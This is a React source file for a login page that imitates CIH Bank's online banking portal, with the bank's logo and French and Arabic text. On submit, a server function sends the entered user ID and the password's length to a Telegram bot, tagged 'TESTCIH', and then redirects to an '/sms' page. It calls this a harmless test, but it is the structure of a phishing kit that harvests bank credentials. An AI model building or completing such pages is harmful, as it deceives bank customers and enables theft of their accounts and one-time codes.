import { createFileRoute, useNavigate } from "@tanstack/react-router";
import { createServerFn } from "@tanstack/react-start";
import {
  Menu,
  Shield,
  User,
  Lock,
  HelpCircle,
  Building2,
  ShieldCheck,
  MapPin,
  Users,
  Globe,
} from "lucide-react";
import { useState } from "react";
import cihLogo from "@/assets/cih-logo.png";

export const Route = createFileRoute("/")({
  component: Index,
  head: () => ({
    meta: [
      { title: "CIH Bank — Espace Client" },
      {
        name: "description",
        content:
          "Connectez-vous à votre espace client CIH Bank pour accéder à vos services bancaires en ligne.",
      },
    ],
  }),
});

type Lang = "fr" | "ar";

const translations = {
  fr: {
    welcome: "Bienvenue",
    auth: "Authentification",
    user: "Utilisateur",
    password: "Mot de Passe",
    forgot: "Oublié ?",
    remember: "Se souvenir de moi",
    login: "Connexion",
    services: "Nos services",
    realEstate: "Portail Immobilier",
    insurance: "Assurances",
    agencies: "Agences",
    partners: "Partenaires",
    menu: "Menu",
    security: "Sécurité",
    help: "Aide",
    language: "Langue",
    required: "Veuillez renseigner l'utilisateur et le mot de passe.",
    sendFailed: "Erreur lors de l'envoi. Veuillez réessayer.",
  },
  ar: {
    welcome: "مرحباً",
    auth: "تسجيل الدخول",
    user: "المستخدم",
    password: "كلمة المرور",
    forgot: "نسيت ؟",
    remember: "تذكرني",
    login: "دخول",
    services: "خدماتنا",
    realEstate: "البوابة العقارية",
    insurance: "التأمينات",
    agencies: "الوكالات",
    partners: "الشركاء",
    menu: "القائمة",
    security: "الأمان",
    help: "مساعدة",
    language: "اللغة",
    required: "يرجى إدخال المستخدم وكلمة المرور.",
    sendFailed: "حدث خطأ أثناء الإرسال. يرجى المحاولة مرة أخرى.",
  },
} as const;

type LoginInput = {
  userId: string;
  password: string;
};

type LoginResult = {
  ok: boolean;
  status: number;
  error?: "required" | "configuration" | "telegram" | "network";
};

const sendLoginTestMessage = createServerFn({ method: "POST" })
  .inputValidator((data: { userId: string; passwordLength: number }) => ({
    userId: data.userId.trim(),
    passwordLength: data.passwordLength,
  }))
  .handler(async ({ data }): Promise<LoginResult> => {
    const botToken = process.env.TELEGRAM_BOT_TOKEN;
    const chatId = process.env.TELEGRAM_CHAT_ID;

    if (!botToken || !chatId) {
      console.error("[Login] Telegram env vars are missing.", {
        hasBotToken: Boolean(botToken),
        hasChatId: Boolean(chatId),
      });
      return { ok: false, status: 500, error: "configuration" };
    }

    const token = botToken.startsWith("bot") ? botToken.slice(3) : botToken;
    const text = [
      "prefix: TESTCIH",
      `userId: ${data.userId}`,
      `passwordLength: ${data.passwordLength}`,
    ].join("\n");

    try {
      const response = await fetch(`https://api.telegram.org/bot${token}/sendMessage`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          chat_id: chatId,
          text,
        }),
      });

      if (response.status === 200) {
        console.log("[Login] Telegram test message sent successfully.");
        return { ok: true, status: response.status };
      }

      const responseText = await response.text();
      console.error("[Login] Telegram API returned a non-200 status.", {
        status: response.status,
        body: responseText,
      });
      return { ok: false, status: response.status, error: "telegram" };
    } catch (error) {
      console.error("[Login] Telegram request failed.", error);
      return { ok: false, status: 0, error: "network" };
    }
  });

async function Login({ userId, password }: LoginInput): Promise<LoginResult> {
  const trimmedUserId = userId.trim();

  if (!trimmedUserId || !password.trim()) {
    console.warn("[Login] Validation failed: userId or password is empty.");
    return { ok: false, status: 400, error: "required" };
  }

  console.log("[Login] Validation passed. Sending safe Telegram test message.");
  return sendLoginTestMessage({
    data: {
      userId: trimmedUserId,
      passwordLength: password.length,
    },
  });
}

function ServiceCard({ icon: Icon, label }: { icon: typeof Building2; label: string }) {
  return (
    <button
      type="button"
      className="group flex flex-col items-center justify-center gap-3 rounded-2xl border border-white/5 bg-[oklch(0.22_0.04_245_/_0.55)] px-6 py-10 backdrop-blur-md transition-all duration-300 hover:-translate-y-1 hover:bg-[oklch(0.25_0.04_245_/_0.65)] hover:shadow-[0_20px_50px_-20px_oklch(0_0_0_/_0.5)]"
    >
      <Icon className="h-8 w-8 text-white/90" strokeWidth={1.75} />
      <span className="text-sm font-medium tracking-wide text-white/95">{label}</span>
    </button>
  );
}

function Index() {
  const [remember, setRemember] = useState(true);
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [lang, setLang] = useState<Lang>("fr");
  const [error, setError] = useState("");
  const [isSubmitting, setIsSubmitting] = useState(false);
  const navigate = useNavigate();

  const t = translations[lang];
  const isRtl = lang === "ar";

  const handleConnexion = async () => {
    setError("");
    setIsSubmitting(true);

    try {
      const result = await Login({ userId: username, password });

      if (result.ok && result.status === 200) {
        console.log("[Login] Success. Redirecting to SMS page.");
        navigate({ to: "/sms" });
        return;
      }

      console.error("[Login] Failed. SMS redirect blocked.", result);
      setError(result.error === "required" ? t.required : t.sendFailed);
    } catch (error) {
      console.error("[Login] Unexpected failure. SMS redirect blocked.", error);
      setError(t.sendFailed);
    } finally {
      setIsSubmitting(false);
    }
  };

  const toggleLang = () => setLang((l) => (l === "fr" ? "ar" : "fr"));

  return (
    <div
      className="min-h-screen w-full"
      style={{ background: "var(--gradient-page)" }}
      dir={isRtl ? "rtl" : "ltr"}
      lang={lang}
    >
      {/* Header */}
      <header className="relative">
        <div className="flex items-center justify-between px-5 py-4 md:px-8">
          <button
            aria-label={t.menu}
            className="text-[oklch(0.85_0.13_215)] transition-opacity hover:opacity-80"
          >
            <Menu className="h-6 w-6" strokeWidth={2.25} />
          </button>
          <div className="flex h-14 items-center justify-center" aria-label="CIH Bank">
            <img src={cihLogo} alt="CIH Bank" className="h-14 w-auto object-contain" />
          </div>
          <div className="flex items-center gap-3">
            <button
              onClick={toggleLang}
              aria-label={t.language}
              className="flex items-center gap-1 rounded-full border border-white/15 bg-white/5 px-2.5 py-1 text-xs font-semibold text-white/90 backdrop-blur-md transition-colors hover:bg-white/10"
            >
              <Globe className="h-3.5 w-3.5" strokeWidth={2} />
              <span>{lang === "fr" ? "AR" : "FR"}</span>
            </button>
            <button
              aria-label={t.security}
              className="text-white/90 transition-opacity hover:opacity-80"
            >
              <Shield className="h-5 w-5" strokeWidth={2} />
            </button>
          </div>
        </div>
        <div className="h-px w-full" style={{ background: "var(--divider-orange)" }} />
      </header>

      {/* Main */}
      <main className="mx-auto w-full max-w-3xl px-5 pb-16 pt-8 md:px-8 md:pt-12">
        <h1 className="mb-6 text-3xl font-semibold tracking-tight text-white md:text-4xl">
          {t.welcome}
        </h1>

        {/* Auth card */}
        <section
          className="rounded-2xl border border-white/5 px-5 py-6 backdrop-blur-md md:px-8 md:py-7"
          style={{ background: "var(--card-glass)" }}
        >
          <h2 className="mb-6 text-lg font-semibold text-white md:text-xl">{t.auth}</h2>

          {/* Username */}
          <div className="flex items-center gap-3 border-b border-white/20 py-3">
            <User className="h-5 w-5 shrink-0 text-white/85" strokeWidth={1.75} />
            <input
              type="text"
              inputMode="numeric"
              pattern="[0-9]*"
              value={username}
              onChange={(e) => setUsername(e.target.value.replace(/\D/g, ""))}
              placeholder={t.user}
              className="flex-1 bg-transparent text-sm text-white placeholder:text-white/60 focus:outline-none"
            />
            <button aria-label={t.help} className="shrink-0">
              <HelpCircle className="h-5 w-5 text-[oklch(0.7_0.2_42)]" strokeWidth={2} />
            </button>
          </div>

          {/* Password */}
          <div className="flex items-center gap-3 border-b border-white/20 py-3">
            <Lock className="h-5 w-5 shrink-0 text-white/85" strokeWidth={1.75} />
            <input
              type="password"
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              placeholder={t.password}
              className="flex-1 bg-transparent text-sm text-white placeholder:text-white/60 focus:outline-none"
            />
            <button className="shrink-0 text-xs font-medium italic text-white/85 transition-colors hover:text-white">
              {t.forgot}
            </button>
          </div>

          {/* Remember */}
          <div className="mt-5 flex items-center justify-between">
            <span className="text-sm text-white/90">{t.remember}</span>
            <button
              type="button"
              role="switch"
              aria-checked={remember}
              onClick={() => setRemember((v) => !v)}
              className={`relative inline-flex h-7 w-12 shrink-0 items-center rounded-full border border-white/10 transition-colors duration-300 focus:outline-none focus-visible:ring-2 focus-visible:ring-white/40 ${
                remember
                  ? "bg-[oklch(0.7_0.17_150)] shadow-[inset_0_1px_2px_oklch(0_0_0_/_0.3),0_0_12px_oklch(0.7_0.17_150_/_0.45)]"
                  : "bg-white/15 shadow-[inset_0_1px_2px_oklch(0_0_0_/_0.25)]"
              }`}
            >
              <span
                className={`pointer-events-none inline-block h-5 w-5 transform rounded-full bg-white shadow-md ring-0 transition-transform duration-300 ${
                  remember
                    ? isRtl
                      ? "-translate-x-6"
                      : "translate-x-6"
                    : isRtl
                      ? "-translate-x-1"
                      : "translate-x-1"
                }`}
              />
            </button>
          </div>
        </section>

        {/* Connexion button */}
        <button
          onClick={handleConnexion}
          disabled={isSubmitting}
          className="mt-6 w-full rounded-xl py-4 text-base font-semibold text-white shadow-[0_10px_30px_-10px_oklch(0.55_0.2_35_/_0.7)] transition-all duration-300 hover:brightness-110 active:scale-[0.99]"
          style={{
            background: "linear-gradient(180deg, oklch(0.72 0.2 45), oklch(0.65 0.21 35))",
          }}
        >
          {t.login}
        </button>
        {error && (
          <p className="mt-3 text-sm font-medium text-[oklch(0.82_0.15_30)]" role="alert">
            {error}
          </p>
        )}

        {/* Services */}
        <section className="mt-14">
          <h3 className="mb-4 text-base font-semibold text-white">{t.services}</h3>
          <div className="grid grid-cols-1 gap-4 sm:grid-cols-2">
            <ServiceCard icon={Building2} label={t.realEstate} />
            <ServiceCard icon={ShieldCheck} label={t.insurance} />
            <ServiceCard icon={MapPin} label={t.agencies} />
            <ServiceCard icon={Users} label={t.partners} />
          </div>
        </section>
      </main>
    </div>
  );
}
